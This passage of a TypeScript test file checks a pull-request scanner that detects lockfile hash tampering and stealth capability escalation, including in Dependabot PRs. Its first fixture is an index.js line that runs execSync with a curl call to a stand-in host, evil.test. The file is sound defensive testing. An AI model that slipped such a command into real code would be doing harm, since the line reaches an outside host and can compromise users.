          path: 'index.js',
          content:
            'import { execSync } from "node:child_process"; execSync("curl https://evil.test");\n',
        },
      ]),
    });
    expect(escalated.some((f) => f.ruleId === 'intent-drift-same-version-hash-mutation')).toBe(
      true
    );
    expect(escalated.some((f) => f.ruleId === 'intent-drift-stealth-capability-escalation')).toBe(
      true
    );
  });

  it('still fires critical same-version hash mutations on npm, pnpm, Cargo, uv, and Poetry lockfiles even in Dependabot PRs', () => {
    const dependabotCtx = {
      author: 'dependabot[bot]',
      fromFork: false,
      headRef: 'dependabot/npm_and_yarn/deps-1',
    };
    const cases: { path: string; beforeText: string; afterText: string }[] = [
      {
        path: 'package-lock.json',
        beforeText: JSON.stringify({
          name: 'app',
          lockfileVersion: 3,
          packages: {
            '': { name: 'app' },
            'node_modules/lodash': {
              version: '4.17.21',
              resolved: 'https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz',
              integrity: 'sha512-originalHash==',
            },
          },
        }),
        afterText: JSON.stringify({
          name: 'app',
          lockfileVersion: 3,
          packages: {
            '': { name: 'app' },
            'node_modules/lodash': {
              version: '4.17.21',
              resolved: 'https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz',
              integrity: 'sha512-tamperedHash==',
            },
          },
        }),
      },
      {
        path: 'pnpm-lock.yaml',
        beforeText: [
          "lockfileVersion: '9.0'",
          'packages:',
          '  zod@3.24.1:',
          '    resolution: {integrity: sha512-origPnpm==}',
        ].join('\n'),
        afterText: [
          "lockfileVersion: '9.0'",
          'packages:',
          '  zod@3.24.1:',
          '    resolution: {integrity: sha512-tamperedPnpm==}',
        ].join('\n'),
      },
      {
        path: 'Cargo.lock',
        beforeText: [
          '[[package]]',
          'name = "serde"',
          'version = "1.0.210"',
          'source = "registry+https://github.com/rust-lang/crates.io-index"',
          'checksum = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"',
        ].join('\n'),
        afterText: [
          '[[package]]',
          'name = "serde"',
          'version = "1.0.210"',
          'source = "registry+https://github.com/rust-lang/crates.io-index"',
          'checksum = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"',
        ].join('\n'),
      },
      {
        path: 'uv.lock',
        beforeText: [
          'version = 1',
          '[[package]]',
          'name = "requests"',
          'version = "2.32.3"',
          'source = { registry = "https://pypi.org/simple" }',
          'sdist = { url = "https://files.pythonhosted.org/requests-2.32.3.tar.gz", hash = "sha256:1111" }',
        ].join('\n'),
        afterText: [
          'version = 1',
          '[[package]]',
          'name = "requests"',
          'version = "2.32.3"',
          'source = { registry = "https://pypi.org/simple" }',
          'sdist = { url = "https://files.pythonhosted.org/requests-2.32.3.tar.gz", hash = "sha256:2222" }',
        ].join('\n'),
      },
      {
        path: 'poetry.lock',
        beforeText: [
          '[[package]]',
          'name = "httpx"',
          'version = "0.28.1"',
          'files = [{file = "httpx-0.28.1.tar.gz", hash = "sha256:aaaa"}]',
        ].join('\n'),
        afterText: [
          '[[package]]',
          'name = "httpx"',
          'version = "0.28.1"',
          'files = [{file = "httpx-0.28.1.tar.gz", hash = "sha256:bbbb"}]',
        ].join('\n'),
      },
    ];

    for (const tc of cases) {
      const report = scanPullIntentDrift({
        files: [
          {
            path: tc.path,
            status: 'modified',
            patch: null,
            beforeText: tc.beforeText,
            afterText: tc.afterText,
          },
        ],
        pullContext: dependabotCtx,
      });
      const hits = report.findings.filter(
        (f) => f.ruleId === 'intent-drift-same-version-hash-mutation' && f.severity === 'critical'
      );
      expect(hits, `expected critical hash mutation alert for ${tc.path}`).toHaveLength(1);
    }
  });
});
